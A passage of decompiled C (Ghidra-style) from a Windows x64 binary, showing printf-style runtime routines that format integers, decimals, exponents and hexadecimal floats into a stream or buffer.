        iVar21 = -1;
        pbVar14[1] = 0x30;
        pbVar12 = pbVar14 + 2;
      }
    }
  }
  if (pbVar12 <= pbVar18) {
    return;
  }
  uVar15 = *(uint *)(param_3 + 1);
  iVar20 = iVar21 + -1;
LAB_140002e80:
  do {
    pbVar12 = pbVar12 + -1;
    if (((uVar15 & 0x4000) == 0) &&
       (iVar5 = *(int *)((longlong)param_3 + 0x24), *(int *)(param_3 + 5) <= iVar5)) {
LAB_140002e72:
      *(int *)((longlong)param_3 + 0x24) = iVar5 + 1;
    }
    else {
      bVar19 = *pbVar12;
      pFVar1 = (FILE *)*param_3;
      if ((uVar15 & 0x2000) == 0) {
        *(byte *)((longlong)&pFVar1->_ptr + (longlong)*(int *)((longlong)param_3 + 0x24)) = bVar19;
        iVar5 = *(int *)((longlong)param_3 + 0x24);
        goto LAB_140002e72;
      }
      *(undefined8 *)(puVar11 + -8) = 0x140002ea7;
      fputc((int)(char)bVar19,pFVar1);
      *(int *)((longlong)param_3 + 0x24) = *(int *)((longlong)param_3 + 0x24) + 1;
    }
    if (pbVar12 <= pbVar18) break;
LAB_140002e7d:
    uVar15 = *(uint *)(param_3 + 1);
  } while( true );
  if (iVar21 < 1) {
    return;
  }
  do {
    while( true ) {
      uVar15 = *(uint *)(param_3 + 1);
LAB_140002eda:
      if (((uVar15 & 0x4000) != 0) ||
         (iVar21 = *(int *)((longlong)param_3 + 0x24), iVar21 < *(int *)(param_3 + 5))) break;
LAB_140002ecb:
      *(int *)((longlong)param_3 + 0x24) = iVar21 + 1;
      bVar22 = iVar20 == 0;
      iVar20 = iVar20 + -1;
      if (bVar22) {
        return;
      }
    }
    pFVar1 = (FILE *)*param_3;
    if ((uVar15 & 0x2000) == 0) {
      *(undefined1 *)((longlong)&pFVar1->_ptr + (longlong)*(int *)((longlong)param_3 + 0x24)) = 0x20
      ;
      iVar21 = *(int *)((longlong)param_3 + 0x24);
      goto LAB_140002ecb;
    }
    *(undefined8 *)(puVar11 + -8) = 0x140002eff;
    fputc(0x20,pFVar1);
    *(int *)((longlong)param_3 + 0x24) = *(int *)((longlong)param_3 + 0x24) + 1;
    bVar22 = iVar20 == 0;
    iVar20 = iVar20 + -1;
    if (bVar22) {
      return;
    }
  } while( true );
}



void FUN_140003150(ulonglong param_1,undefined8 *param_2)

{
  char *pcVar1;
  char cVar2;
  FILE *pFVar3;
  longlong lVar4;
  int iVar5;
  ulonglong uVar6;
  undefined1 *puVar7;
  undefined1 *puVar8;
  undefined1 *puVar9;
  int iVar10;
  uint uVar11;
  int iVar12;
  char *pcVar13;
  char *_Dst;
  bool bVar14;
  undefined8 uStack_70;
  undefined1 auStack_68 [32];
  char local_48 [8];
  
  iVar5 = *(int *)(param_2 + 2);
  uVar11 = *(uint *)(param_2 + 1);
  iVar10 = *(int *)((longlong)param_2 + 0xc);
  uStack_70 = 0x1400031a5;
  uVar6 = FUN_140002670();
  lVar4 = -uVar6;
  puVar8 = auStack_68 + lVar4;
  puVar7 = auStack_68 + lVar4;
  puVar9 = auStack_68 + lVar4;
  pcVar1 = local_48 + lVar4;
  if ((uVar11 & 0x80) == 0) {
LAB_1400031c3:
    if (param_1 != 0) goto LAB_1400031cc;
    bVar14 = true;
    pcVar13 = pcVar1;
    _Dst = pcVar1;
    iVar12 = iVar5;
    if (0 < iVar5) goto LAB_14000326a;
LAB_140003286:
    puVar9 = puVar8;
    if ((iVar5 == 0) || (!bVar14)) goto LAB_140003293;
  }
  else {
    if (-1 < (longlong)param_1) {
      uVar11 = uVar11 & 0xffffff7f;
      *(uint *)(param_2 + 1) = uVar11;
      goto LAB_1400031c3;
    }
    param_1 = -param_1;
LAB_1400031cc:
    pcVar13 = pcVar1;
    while( true ) {
      if ((((pcVar1 != pcVar13) && ((uVar11 & 0x1000) != 0)) && (*(short *)(param_2 + 4) != 0)) &&
         (((longlong)pcVar13 - (longlong)pcVar1 & 0x8000000000000003U) == 3)) {
        *pcVar13 = ',';
        pcVar13 = pcVar13 + 1;
      }
      _Dst = pcVar13 + 1;
      *pcVar13 = (char)param_1 + (char)(param_1 / 10) * -10 + '0';
      if (param_1 < 10) break;
      param_1 = param_1 / 10;
      pcVar13 = _Dst;
    }
    if (iVar5 < 1) {
LAB_140003280:
      bVar14 = pcVar1 == _Dst;
      puVar8 = puVar7;
      goto LAB_140003286;
    }
    iVar12 = iVar5 - ((int)_Dst - (int)pcVar1);
    pcVar13 = _Dst;
    if (0 < iVar12) {
LAB_14000326a:
      _Dst = pcVar13 + iVar12;
      *(undefined8 *)(auStack_68 + lVar4 + -8) = 0x140003280;
      memset(pcVar13,0x30,(longlong)iVar12);
      puVar7 = auStack_68 + lVar4;
      goto LAB_140003280;
    }
    if (pcVar1 != _Dst) goto LAB_140003293;
    _Dst = pcVar1;
    puVar9 = auStack_68 + lVar4;
  }
  *_Dst = '0';
  _Dst = _Dst + 1;
LAB_140003293:
  if (0 < iVar10) {
    iVar10 = iVar10 - ((int)_Dst - (int)pcVar1);
    *(int *)((longlong)param_2 + 0xc) = iVar10;
    if (0 < iVar10) {
      if ((uVar11 & 0x1c0) != 0) {
        *(int *)((longlong)param_2 + 0xc) = iVar10 + -1;
      }
      if ((iVar5 < 0) && ((uVar11 & 0x600) == 0x200)) {
        iVar5 = *(int *)((longlong)param_2 + 0xc);
        *(int *)((longlong)param_2 + 0xc) = iVar5 + -1;
        if (0 < iVar5) {
          *(undefined8 *)(puVar9 + -8) = 0x140003488;
          memset(_Dst,0x30,(longlong)iVar5);
          *(undefined4 *)((longlong)param_2 + 0xc) = 0xffffffff;
          _Dst = _Dst + iVar5;
        }
      }
      else if (((uVar11 & 0x400) == 0) &&
              (iVar5 = *(int *)((longlong)param_2 + 0xc),
              *(int *)((longlong)param_2 + 0xc) = iVar5 + -1, 0 < iVar5)) {
        do {
          *(undefined8 *)(puVar9 + -8) = 0x1400034bd;
          FUN_1400027f0(0x20,param_2);
          iVar5 = *(int *)((longlong)param_2 + 0xc);
          *(int *)((longlong)param_2 + 0xc) = iVar5 + -1;
        } while (0 < iVar5);
        uVar11 = *(uint *)(param_2 + 1);
      }
    }
  }
  if ((uVar11 & 0x80) == 0) {
    if ((uVar11 & 0x100) == 0) {
      if ((uVar11 & 0x40) != 0) {
        *_Dst = ' ';
        _Dst = _Dst + 1;
      }
    }
    else {
      *_Dst = '+';
      _Dst = _Dst + 1;
    }
  }
  else {
    *_Dst = '-';
    _Dst = _Dst + 1;
  }
  if (_Dst <= pcVar1) {
LAB_14000333d:
    iVar5 = *(int *)((longlong)param_2 + 0xc);
    while( true ) {
      *(int *)((longlong)param_2 + 0xc) = iVar5 + -1;
      if (iVar5 < 1) break;
      if (((*(uint *)(param_2 + 1) & 0x4000) != 0) ||
         (iVar10 = *(int *)((longlong)param_2 + 0x24), iVar5 = iVar5 + -1,
         iVar10 < *(int *)(param_2 + 5))) {
        pFVar3 = (FILE *)*param_2;
        if ((*(uint *)(param_2 + 1) & 0x2000) == 0) {
          *(undefined1 *)((longlong)&pFVar3->_ptr + (longlong)*(int *)((longlong)param_2 + 0x24)) =
               0x20;
          iVar10 = *(int *)((longlong)param_2 + 0x24);
          iVar5 = *(int *)((longlong)param_2 + 0xc);
        }
        else {
          *(undefined8 *)(puVar9 + -8) = 0x14000338a;
          fputc(0x20,pFVar3);
          iVar10 = *(int *)((longlong)param_2 + 0x24);
          iVar5 = *(int *)((longlong)param_2 + 0xc);
        }
      }
      *(int *)((longlong)param_2 + 0x24) = iVar10 + 1;
    }
    return;
  }
  do {
    _Dst = _Dst + -1;
    if (((uVar11 & 0x4000) == 0) &&
       (iVar5 = *(int *)((longlong)param_2 + 0x24), *(int *)(param_2 + 5) <= iVar5)) {
LAB_1400032fa:
      *(int *)((longlong)param_2 + 0x24) = iVar5 + 1;
    }
    else {
      cVar2 = *_Dst;
      pFVar3 = (FILE *)*param_2;
      if ((uVar11 & 0x2000) == 0) {
        *(char *)((longlong)&pFVar3->_ptr + (longlong)*(int *)((longlong)param_2 + 0x24)) = cVar2;
        iVar5 = *(int *)((longlong)param_2 + 0x24);
        goto LAB_1400032fa;
      }
      *(undefined8 *)(puVar9 + -8) = 0x14000332f;
      fputc((int)cVar2,pFVar3);
      *(int *)((longlong)param_2 + 0x24) = *(int *)((longlong)param_2 + 0x24) + 1;
    }
    if (pcVar1 == _Dst) goto LAB_14000333d;
    uVar11 = *(uint *)(param_2 + 1);
  } while( true );
}



void FUN_140003500(undefined8 *param_1)

{
  char cVar1;
  FILE *_File;
  int iVar2;
  ulonglong uVar3;
  longlong lVar4;
  lconv *plVar5;
  longlong lVar6;
  WCHAR WVar7;
  LPSTR pCVar8;
  LPSTR pCVar9;
  undefined8 auStack_60 [5];
  CHAR aCStack_38 [6];
  WCHAR local_32;
  byte local_30 [8];
  
  if (*(int *)((longlong)param_1 + 0x14) == -3) {
    local_30[0] = 0;
    local_30[1] = 0;
    local_30[2] = 0;
    local_30[3] = 0;
    local_30[4] = 0;
    local_30[5] = 0;
    local_30[6] = 0;
    local_30[7] = 0;
    auStack_60[0] = 0x140003601;
    plVar5 = localeconv();
    auStack_60[0] = 0x140003616;
    lVar6 = FUN_140007870(&local_32,(byte *)plVar5->decimal_point,0x10,local_30);
    if ((int)lVar6 < 1) {
      local_32 = *(WCHAR *)(param_1 + 3);
    }
    else {
      *(WCHAR *)(param_1 + 3) = local_32;
    }
    *(int *)((longlong)param_1 + 0x14) = (int)lVar6;
    WVar7 = local_32;
  }
  else {
    WVar7 = *(WCHAR *)(param_1 + 3);
  }
  if (WVar7 == L'\0') {
    auStack_60[0] = 0x1400035dd;
    FUN_1400027f0(0x2e,param_1);
    return;
  }
  auStack_60[0] = 0x14000353d;
  uVar3 = FUN_140002670();
  lVar6 = -uVar3;
  local_30[0] = 0;
  local_30[1] = 0;
  local_30[2] = 0;
  local_30[3] = 0;
  local_30[4] = 0;
  local_30[5] = 0;
  local_30[6] = 0;
  local_30[7] = 0;
  *(undefined8 *)((longlong)auStack_60 + lVar6) = 0x140003559;
  lVar4 = FUN_1400075c0(aCStack_38 + lVar6,WVar7);
  if ((int)lVar4 < 1) {
    *(undefined8 *)((longlong)auStack_60 + lVar6) = 0x14000363d;
    FUN_1400027f0(0x2e,param_1);
  }
  else {
    pCVar8 = aCStack_38 + lVar6;
    do {
      while( true ) {
        pCVar9 = pCVar8 + 1;
        if (((*(uint *)(param_1 + 1) & 0x4000) != 0) ||
           (iVar2 = *(int *)((longlong)param_1 + 0x24), iVar2 < *(int *)(param_1 + 5))) break;
LAB_14000357a:
        *(int *)((longlong)param_1 + 0x24) = iVar2 + 1;
        pCVar8 = pCVar9;
        if (aCStack_38 + (ulonglong)((int)lVar4 - 1) + lVar6 + 1 == pCVar9) {
          return;
        }
      }
      cVar1 = *pCVar8;
      _File = (FILE *)*param_1;
      if ((*(uint *)(param_1 + 1) & 0x2000) == 0) {
        *(char *)((longlong)&_File->_ptr + (longlong)*(int *)((longlong)param_1 + 0x24)) = cVar1;
        iVar2 = *(int *)((longlong)param_1 + 0x24);
        goto LAB_14000357a;
      }
      *(undefined8 *)((longlong)auStack_60 + lVar6) = 0x1400035ad;
      fputc((int)cVar1,_File);
      *(int *)((longlong)param_1 + 0x24) = *(int *)((longlong)param_1 + 0x24) + 1;
      pCVar8 = pCVar9;
    } while (aCStack_38 + (ulonglong)((int)lVar4 - 1) + lVar6 + 1 != pCVar9);
  }
  return;
}



void FUN_140003650(int param_1,char *param_2,int param_3,undefined8 *param_4)

{
  char cVar1;
  int iVar2;
  int iVar3;
  uint uVar4;
  
  iVar2 = *(int *)((longlong)param_4 + 0xc);
  if (param_3 < 1) {
    if (iVar2 < 1) {
      if ((iVar2 != 0) || (-1 < *(int *)(param_4 + 2))) goto LAB_1400037d7;
      iVar2 = -*(int *)(param_4 + 2);
      *(int *)((longlong)param_4 + 0xc) = iVar2;
      if ((*(byte *)((longlong)param_4 + 9) & 8) != 0) goto LAB_140003699;
LAB_1400036b4:
      if (param_1 == 0) {
        uVar4 = *(uint *)(param_4 + 1);
        if ((uVar4 & 0x1c0) != 0) {
          *(int *)((longlong)param_4 + 0xc) = iVar2 + -1;
          if ((iVar2 + -1 != 0) && ((uVar4 & 0x600) == 0)) goto LAB_1400038b3;
          goto LAB_1400036ff;
        }
        if ((uVar4 & 0x600) == 0) {
          iVar2 = iVar2 + -1;
          goto LAB_1400038b6;
        }
        goto LAB_140003720;
      }
      *(int *)((longlong)param_4 + 0xc) = iVar2 + -1;
      if ((iVar2 + -1 != 0) && ((*(uint *)(param_4 + 1) & 0x600) == 0)) {
LAB_1400038b3:
        iVar2 = iVar2 + -2;
LAB_1400038b6:
        *(int *)((longlong)param_4 + 0xc) = iVar2;
        do {
          FUN_1400027f0(0x20,param_4);
          iVar2 = *(int *)((longlong)param_4 + 0xc);
          *(int *)((longlong)param_4 + 0xc) = iVar2 + -1;
        } while (0 < iVar2);
        goto LAB_1400036f3;
      }
    }
    else {
      iVar3 = *(int *)(param_4 + 2);
      iVar2 = iVar2 + -1;
      if (iVar3 < iVar2) goto LAB_14000368c;
LAB_1400037d7:
      *(undefined4 *)((longlong)param_4 + 0xc) = 0xffffffff;
      if (param_1 == 0) goto LAB_1400036fc;
    }
LAB_1400037f0:
    FUN_1400027f0(0x2d,param_4);
  }
  else {
    if (iVar2 < param_3) {
      *(undefined4 *)((longlong)param_4 + 0xc) = 0xffffffff;
      if (((*(byte *)((longlong)param_4 + 9) & 0x10) != 0) && (*(short *)(param_4 + 4) != 0)) {
        iVar2 = -1;
LAB_140003931:
        uVar4 = (param_3 + 2U) / 3;
        iVar3 = (uVar4 - 1) - iVar2;
        if (uVar4 != 1) {
          do {
            if (iVar2 < 1) goto LAB_1400036f3;
            iVar2 = iVar2 + -1;
            *(int *)((longlong)param_4 + 0xc) = iVar2;
          } while (iVar3 + iVar2 != 0);
        }
        goto LAB_1400036b0;
      }
    }
    else {
      iVar3 = *(int *)(param_4 + 2);
      iVar2 = iVar2 - param_3;
      if (iVar3 < iVar2) {
LAB_14000368c:
        iVar2 = iVar2 - iVar3;
        *(int *)((longlong)param_4 + 0xc) = iVar2;
        if ((iVar3 < 1) && ((*(uint *)(param_4 + 1) & 0x800) == 0)) {
          if ((param_3 < 1) || ((*(uint *)(param_4 + 1) & 0x1000) == 0)) goto LAB_1400036b4;
        }
        else {
LAB_140003699:
          iVar2 = iVar2 + -1;
          *(int *)((longlong)param_4 + 0xc) = iVar2;
          if ((param_3 < 1) || ((*(byte *)((longlong)param_4 + 9) & 0x10) == 0)) goto LAB_1400036b0;
        }
LAB_1400039a7:
        if (*(short *)(param_4 + 4) != 0) goto LAB_140003931;
      }
      else {
        *(undefined4 *)((longlong)param_4 + 0xc) = 0xffffffff;
        iVar2 = -1;
        if ((*(byte *)((longlong)param_4 + 9) & 0x10) != 0) goto LAB_1400039a7;
      }
LAB_1400036b0:
      if (0 < iVar2) goto LAB_1400036b4;
    }
LAB_1400036f3:
    if (param_1 != 0) goto LAB_1400037f0;
LAB_1400036fc:
    uVar4 = *(uint *)(param_4 + 1);
LAB_1400036ff:
    if ((uVar4 & 0x100) == 0) {
      if ((uVar4 & 0x40) != 0) {
        FUN_1400027f0(0x20,param_4);
      }
    }
    else {
      FUN_1400027f0(0x2b,param_4);
    }
  }
LAB_140003720:
  if ((0 < *(int *)((longlong)param_4 + 0xc)) && ((*(uint *)(param_4 + 1) & 0x600) == 0x200)) {
    *(int *)((longlong)param_4 + 0xc) = *(int *)((longlong)param_4 + 0xc) + -1;
    do {
      FUN_1400027f0(0x30,param_4);
      iVar2 = *(int *)((longlong)param_4 + 0xc);
      *(int *)((longlong)param_4 + 0xc) = iVar2 + -1;
    } while (0 < iVar2);
  }
  if (param_3 < 1) {
    FUN_1400027f0(0x30,param_4);
    iVar2 = *(int *)(param_4 + 2);
    if ((0 < iVar2) || ((*(byte *)((longlong)param_4 + 9) & 8) != 0)) goto LAB_140003868;
    if (param_3 == 0) goto LAB_1400037a9;
  }
  else {
    while( true ) {
      cVar1 = *param_2;
      iVar2 = 0x30;
      if (cVar1 != '\0') {
        param_2 = param_2 + 1;
        iVar2 = (int)cVar1;
      }
      FUN_1400027f0(iVar2,param_4);
      param_3 = param_3 + -1;
      if (param_3 == 0) break;
      if ((((*(byte *)((longlong)param_4 + 9) & 0x10) != 0) && (*(short *)(param_4 + 4) != 0)) &&
         ((uint)(param_3 * -0x55555555) < 0x55555556)) {
        FUN_140002850((longlong)(param_4 + 4),1,param_4);
      }
    }
    iVar2 = *(int *)(param_4 + 2);
    if (0 < iVar2) {
      FUN_140003500(param_4);
      goto LAB_140003833;
    }
    param_3 = 0;
    if ((*(byte *)((longlong)param_4 + 9) & 8) == 0) {
LAB_1400037a9:
      *(int *)(param_4 + 2) = iVar2 + -1;
      return;
    }
LAB_140003868:
    FUN_140003500(param_4);
    if (param_3 == 0) goto LAB_140003833;
    iVar2 = *(int *)(param_4 + 2);
  }
  *(int *)(param_4 + 2) = iVar2 + param_3;
  do {
    FUN_1400027f0(0x30,param_4);
    param_3 = param_3 + 1;
  } while (param_3 != 0);
LAB_140003833:
  while (iVar2 = *(int *)(param_4 + 2), *(int *)(param_4 + 2) = iVar2 + -1, 0 < iVar2) {
    cVar1 = *param_2;
    iVar2 = 0x30;
    if (cVar1 != '\0') {
      param_2 = param_2 + 1;
      iVar2 = (int)cVar1;
    }
    FUN_1400027f0(iVar2,param_4);
  }
  return;
}



void FUN_140003a30(int param_1,char *param_2,int param_3,undefined8 *param_4)

{
  uint uVar1;
  ulonglong uVar2;
  int iVar3;
  int iVar4;
  
  iVar4 = 1;
  iVar3 = param_3 + -1;
  uVar2 = (ulonglong)iVar3;
  while (iVar3 = iVar3 / 10, iVar3 != 0) {
    iVar4 = iVar4 + 1;
  }
  iVar3 = *(int *)((longlong)param_4 + 0x2c);
  if (iVar3 == -1) {
    *(undefined4 *)((longlong)param_4 + 0x2c) = 2;
    iVar3 = 2;
  }
  if (iVar3 <= iVar4) {
    iVar3 = iVar4;
  }
  iVar4 = *(int *)((longlong)param_4 + 0xc) - (iVar3 + 2);
  if (*(int *)((longlong)param_4 + 0xc) <= iVar3 + 2) {
    iVar4 = -1;
  }
  *(int *)((longlong)param_4 + 0xc) = iVar4;
  FUN_140003650(param_1,param_2,1,param_4);
  uVar1 = *(uint *)(param_4 + 1);
  *(undefined4 *)(param_4 + 2) = *(undefined4 *)((longlong)param_4 + 0x2c);
  *(uint *)(param_4 + 1) = uVar1 | 0x1c0;
  FUN_1400027f0(uVar1 & 0x20 | 0x45,param_4);
  *(int *)((longlong)param_4 + 0xc) = *(int *)((longlong)param_4 + 0xc) + iVar3 + 1;
  FUN_140003150(uVar2,param_4);
  return;
}



void FUN_140003b10(undefined1 (*param_1) [10],undefined8 *param_2)

{
  char *pcVar1;
  uint uVar2;
  undefined1 local_38 [2] [10];
  uint local_20;
  uint local_1c;
  
  local_38[0] = *param_1;
  if (*(int *)(param_2 + 2) < 0) {
    *(undefined4 *)(param_2 + 2) = 6;
    uVar2 = 7;
  }
  else {
    uVar2 = *(int *)(param_2 + 2) + 1;
  }
  pcVar1 = (char *)FUN_140002700(2,(ulonglong *)local_38,uVar2,&local_1c,&local_20);
  if (local_1c == 0xffff8000) {
    FUN_140002b90(local_20,(longlong)pcVar1,param_2);
    FUN_140004d80((longlong)pcVar1);
    return;
  }
  FUN_140003a30(local_20,pcVar1,local_1c,param_2);
  FUN_140004d80((longlong)pcVar1);
  return;
}



void FUN_140003bb0(undefined1 (*param_1) [10],undefined8 *param_2)

{
  int iVar1;
  char *pcVar2;
  int iVar3;
  uint uVar4;
  undefined1 local_38 [2] [10];
  uint local_20;
  uint local_1c;
  
  uVar4 = *(uint *)(param_2 + 2);
  local_38[0] = *param_1;
  if ((int)uVar4 < 0) {
    *(undefined4 *)(param_2 + 2) = 6;
    uVar4 = 6;
  }
  pcVar2 = (char *)FUN_140002700(3,(ulonglong *)local_38,uVar4,&local_1c,&local_20);
  if (local_1c == 0xffff8000) {
    FUN_140002b90(local_20,(longlong)pcVar2,param_2);
  }
  else {
    FUN_140003650(local_20,pcVar2,local_1c,param_2);
    iVar1 = *(int *)((longlong)param_2 + 0xc);
    while( true ) {
      *(int *)((longlong)param_2 + 0xc) = iVar1 + -1;
      if (iVar1 < 1) break;
      if (((*(uint *)(param_2 + 1) & 0x4000) != 0) ||
         (iVar3 = *(int *)((longlong)param_2 + 0x24), iVar1 = iVar1 + -1,
         iVar3 < *(int *)(param_2 + 5))) {
        if ((*(uint *)(param_2 + 1) & 0x2000) == 0) {
          *(undefined1 *)
           ((longlong)&((FILE *)*param_2)->_ptr + (longlong)*(int *)((longlong)param_2 + 0x24)) =
               0x20;
          iVar3 = *(int *)((longlong)param_2 + 0x24);
          iVar1 = *(int *)((longlong)param_2 + 0xc);
        }
        else {
          fputc(0x20,(FILE *)*param_2);
          iVar3 = *(int *)((longlong)param_2 + 0x24);
          iVar1 = *(int *)((longlong)param_2 + 0xc);
        }
      }
      *(int *)((longlong)param_2 + 0x24) = iVar3 + 1;
    }
  }
  FUN_140004d80((longlong)pcVar2);
  return;
}



void FUN_140003c90(undefined1 (*param_1) [10],undefined8 *param_2)

{
  int iVar1;
  char *_Str;
  size_t sVar2;
  uint uVar3;
  undefined1 local_48 [2] [10];
  uint local_30;
  uint local_2c [3];
  
  uVar3 = *(uint *)(param_2 + 2);
  local_48[0] = *param_1;
  if ((int)uVar3 < 0) {
    *(undefined4 *)(param_2 + 2) = 6;
    uVar3 = 6;
  }
  else if (uVar3 == 0) {
    *(undefined4 *)(param_2 + 2) = 1;
    uVar3 = 1;
  }
  _Str = (char *)FUN_140002700(2,(ulonglong *)local_48,uVar3,local_2c,&local_30);
  if (local_2c[0] == 0xffff8000) {
    FUN_140002b90(local_30,(longlong)_Str,param_2);
  }
  else if (((int)local_2c[0] < -3) || (*(int *)(param_2 + 2) < (int)local_2c[0])) {
    if ((*(uint *)(param_2 + 1) & 0x800) == 0) {
      sVar2 = strlen(_Str);
      iVar1 = (int)sVar2;
    }
    else {
      iVar1 = *(int *)(param_2 + 2);
    }
    *(int *)(param_2 + 2) = iVar1 + -1;
    FUN_140003a30(local_30,_Str,local_2c[0],param_2);
  }
  else {
    if ((*(uint *)(param_2 + 1) & 0x800) == 0) {
      sVar2 = strlen(_Str);
      iVar1 = (int)sVar2 - local_2c[0];
      *(int *)(param_2 + 2) = iVar1;
      if ((iVar1 < 0) && (0 < *(int *)((longlong)param_2 + 0xc))) {
        *(int *)((longlong)param_2 + 0xc) = iVar1 + *(int *)((longlong)param_2 + 0xc);
      }
    }
    else {
      *(uint *)(param_2 + 2) = *(int *)(param_2 + 2) - local_2c[0];
    }
    FUN_140003650(local_30,_Str,local_2c[0],param_2);
    while (iVar1 = *(int *)((longlong)param_2 + 0xc), *(int *)((longlong)param_2 + 0xc) = iVar1 + -1
          , 0 < iVar1) {
      FUN_1400027f0(0x20,param_2);
    }
  }
  FUN_140004d80((longlong)_Str);
  return;
}



void FUN_140003df0(ulonglong param_1,short param_2,undefined8 *param_3)

{
  char cVar1;
  byte bVar2;
  uint uVar3;
  int iVar4;
  int iVar5;
  ulonglong uVar6;
  byte *pbVar7;
  short sVar8;
  int iVar9;
  uint uVar10;
  int iVar11;
  ulonglong uVar12;
  int iVar13;
  short local_5a;
  byte local_58;
  byte local_57 [31];
  
  uVar10 = *(uint *)(param_3 + 2);
  cVar1 = (char)uVar10;
  if ((param_2 == 0) && (param_1 == 0)) {
    if (uVar10 < 0xf) {
      uVar12 = 0;
      sVar8 = 0;
      uVar6 = 4L << (('\x0e' - cVar1) * '\x04' & 0x3fU);
LAB_140003f2b:
      param_1 = uVar6 * 2 >> (('\x0f' - cVar1) * '\x04' & 0x3fU);
      if ((param_1 == 0) && (uVar10 == 0)) goto LAB_140003f49;
      goto LAB_140003efc;
    }
    if (0 < (int)uVar10) {
      uVar12 = 0;
      sVar8 = 0;
      param_1 = 0;
      iVar5 = 0x10;
      goto LAB_140003e3d;
    }
    uVar10 = *(uint *)(param_3 + 1);
    uVar12 = 0;
    sVar8 = 0;
LAB_140003f51:
    pbVar7 = &local_58;
    if ((uVar10 & 0x800) != 0) {
LAB_140003f5d:
      local_58 = 0x2e;
      pbVar7 = local_57;
    }
    iVar5 = *(int *)((longlong)param_3 + 0xc);
    *pbVar7 = 0x30;
    pbVar7 = pbVar7 + 1;
  }
  else {
    sVar8 = param_2 + -3;
    if (uVar10 < 0xf) {
      uVar6 = (4L << (('\x0e' - cVar1) * '\x04' & 0x3fU)) + (param_1 >> 1);
      if (-1 < (longlong)uVar6) {
        uVar12 = (ulonglong)sVar8;
        goto LAB_140003f2b;
      }
      sVar8 = param_2 + 1;
      uVar12 = (ulonglong)sVar8;
      param_1 = (uVar6 >> 3) >> (('\x0f' - cVar1) * '\x04' & 0x3fU);
LAB_140003efc:
      iVar5 = uVar10 + 1;
    }
    else {
      uVar12 = (ulonglong)sVar8;
      iVar5 = 0x10;
      if ((param_1 == 0) && ((int)uVar10 < 1)) {
LAB_140003f49:
        uVar10 = *(uint *)(param_3 + 1);
        goto LAB_140003f51;
      }
    }
LAB_140003e3d:
    uVar10 = *(uint *)(param_3 + 1);
    pbVar7 = &local_58;
    do {
      uVar3 = (uint)param_1 & 0xf;
      cVar1 = (char)uVar3;
      if (iVar5 == 1) {
        if (((&local_58 < pbVar7) || ((uVar10 & 0x800) != 0)) || (0 < *(int *)(param_3 + 2))) {
          *pbVar7 = 0x2e;
          pbVar7 = pbVar7 + 1;
          goto LAB_140003ea5;
        }
        if ((param_1 & 0xf) == 0) {
          if (*(int *)(param_3 + 2) == 0) {
            *pbVar7 = 0x30;
            pbVar7 = pbVar7 + 1;
          }
          break;
        }
LAB_140003ea9:
        if (uVar3 < 10) {
LAB_140003e70:
          bVar2 = cVar1 + 0x30;
        }
        else {
          bVar2 = cVar1 + 0x37U | (byte)uVar10 & 0x20;
        }
        *pbVar7 = bVar2;
        pbVar7 = pbVar7 + 1;
      }
      else {
        if (0 < *(int *)(param_3 + 2)) {
          *(int *)(param_3 + 2) = *(int *)(param_3 + 2) + -1;
        }
LAB_140003ea5:
        if ((param_1 & 0xf) != 0) goto LAB_140003ea9;
        if ((&local_58 < pbVar7) || (-1 < *(int *)(param_3 + 2))) goto LAB_140003e70;
      }
      param_1 = param_1 >> 4;
      iVar5 = iVar5 + -1;
    } while (iVar5 != 0);
    if (pbVar7 == &local_58) {
      if (*(int *)(param_3 + 2) < 1) goto LAB_140003f51;
      goto LAB_140003f5d;
    }
    iVar5 = *(int *)((longlong)param_3 + 0xc);
  }
  iVar13 = 2;
  if (0 < iVar5) {
    iVar13 = 2;
    iVar9 = (int)pbVar7 - (int)&local_58;
    if (0 < *(int *)(param_3 + 2)) {
      iVar9 = *(int *)(param_3 + 2) + iVar9;
    }
    iVar4 = (iVar9 + 6) - (uint)((uVar10 & 0x1c0) == 0);
    iVar9 = ((int)sVar8 / 10 + (int)((longlong)sVar8 >> 0x3f)) - ((int)sVar8 >> 0x1f);
    iVar11 = iVar4;
    if (iVar9 != 0) {
      do {
        iVar11 = iVar11 + 1;
        iVar9 = iVar9 / 10;
      } while (iVar9 != 0);
      iVar13 = (int)(short)(((short)iVar11 - (short)iVar4) + 2);
    }
    if (iVar11 < iVar5) {
      iVar5 = iVar5 - iVar11;
      if ((uVar10 & 0x600) == 0) {
        *(int *)((longlong)param_3 + 0xc) = iVar5 + -1;
        do {
          FUN_1400027f0(0x20,param_3);
          iVar5 = *(int *)((longlong)param_3 + 0xc);
          *(int *)((longlong)param_3 + 0xc) = iVar5 + -1;
        } while (0 < iVar5);
        uVar10 = *(uint *)(param_3 + 1);
        goto joined_r0x000140003f83;
      }
    }
    else {
      iVar5 = -1;
    }
    *(int *)((longlong)param_3 + 0xc) = iVar5;
  }
joined_r0x000140003f83:
  if ((uVar10 & 0x80) == 0) {
    if ((uVar10 & 0x100) == 0) {
      if ((uVar10 & 0x40) != 0) {
        FUN_1400027f0(0x20,param_3);
      }
    }
    else {
      FUN_1400027f0(0x2b,param_3);
    }
  }
  else {
    FUN_1400027f0(0x2d,param_3);
  }
  FUN_1400027f0(0x30,param_3);
  FUN_1400027f0(*(uint *)(param_3 + 1) & 0x20 | 0x58,param_3);
  if ((0 < *(int *)((longlong)param_3 + 0xc)) && ((*(byte *)((longlong)param_3 + 9) & 2) != 0)) {
    *(int *)((longlong)param_3 + 0xc) = *(int *)((longlong)param_3 + 0xc) + -1;
    do {
      FUN_1400027f0(0x30,param_3);
      iVar5 = *(int *)((longlong)param_3 + 0xc);
      *(int *)((longlong)param_3 + 0xc) = iVar5 + -1;
    } while (0 < iVar5);
  }
  if (&local_58 < pbVar7) {
    do {
      iVar5 = (int)(char)pbVar7[-1];
      pbVar7 = pbVar7 + -1;
      if (iVar5 == 0x2e) {
        FUN_140003500(param_3);
      }
      else if (iVar5 == 0x2c) {
        local_5a = *(short *)(param_3 + 4);
        if (local_5a != 0) {
          FUN_140002850((longlong)&local_5a,1,param_3);
        }
      }
      else {
        FUN_1400027f0(iVar5,param_3);
      }
    } while (pbVar7 != &local_58);
  }
  while (iVar5 = *(int *)(param_3 + 2), *(int *)(param_3 + 2) = iVar5 + -1, 0 < iVar5) {
    FUN_1400027f0(0x30,param_3);
  }
  FUN_1400027f0(*(uint *)(param_3 + 1) & 0x20 | 0x50,param_3);
  *(int *)((longlong)param_3 + 0xc) = *(int *)((longlong)param_3 + 0xc) + iVar13;
  *(uint *)(param_3 + 1) = *(uint *)(param_3 + 1) | 0x1c0;
  FUN_140003150(uVar12,param_3);
  return;
}



// WARNING: Type propagation algorithm not settling

